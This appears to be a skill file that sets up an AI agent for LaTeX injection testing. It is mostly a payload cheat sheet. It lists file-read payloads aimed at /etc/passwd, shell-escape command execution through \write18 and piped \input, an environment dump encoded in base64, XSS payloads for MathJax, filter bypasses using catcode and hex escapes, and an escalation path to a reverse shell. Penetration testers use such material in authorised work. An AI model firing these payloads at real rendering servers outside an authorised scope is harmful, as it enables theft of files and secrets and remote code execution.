---
name: latex-injection
description: "LaTeX injection testing. Use when user input is compiled by a LaTeX/TeX engine (server-side PDF generation, math rendering) — aim for file read and RCE."
metadata:
  user-invocable: "true"
---

# LaTeX Injection

## Shortcut
If your input is compiled into a PDF/document, test file read with `\input{/etc/passwd}` or `\lstinputlisting{/etc/passwd}`. For RCE, try `\immediate\write18{id}` (needs `--shell-escape`) or `\input{|"id"}`. If `\usepackage` is blocked (past the preamble), use `\catcode` tricks or `^^`-hex to smuggle commands.

## Detection
- Submit `\input{/etc/hostname}` or `\verbatiminput{/etc/passwd}`; check if file content appears in the output PDF.
- Submit `\immediate\write18{id}\input{output}` — if `uid=` appears, shell-escape is on (RCE).
- False positives: input HTML-escaped or rendered literally (not compiled) isn't LaTeX injection. Confirm TeX macros execute.

## Payloads
File read:
```tex
\input{/etc/passwd}
\lstinputlisting{/etc/passwd}
\usepackage{verbatim}\verbatiminput{/etc/passwd}    % raw, no interpretation
\newread\f \openin\f=/etc/issue \read\f to\l \text{\l} \closein\f
```
Command execution (needs `--shell-escape`):
```tex
\immediate\write18{id > output}\input{output}
\immediate\write18{env | base64 > o.tex}\input{o.tex}   % avoid bad chars
\input|ls|base64
\input{|"/bin/hostname"}
```
XSS (LaTeX->HTML / MathJax):
```tex
\url{javascript:alert(1)}   \href{javascript:alert(1)}{x}
\unicode{<img src=1 onerror=alert(1)>}
```

## Bypasses
- Past preamble (`\usepackage` unavailable): deactivate special chars then input scripts:
```tex
\catcode`\$=12 \catcode`\#=12 \catcode`\_=12 \catcode`\&=12 \input{script.pl}
```
- Blacklisted keyword: `^^`-hex a char, e.g. `\lstin^^70utlisting{/etc/passwd}` (`^^70`=`p`).

## Escalation & Impact
- `\write18` RCE -> shell on the rendering server (`id`, then reverse shell in scope).
- File read -> source/secret disclosure. Report with `id` or one secret file as proof.

## Tools
- [SSTImap](https://github.com/vladko312/SSTImap) can help detect; otherwise manual Repeater.

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/LaTeX%20Injection
- https://0day.work/hacking-with-latex/
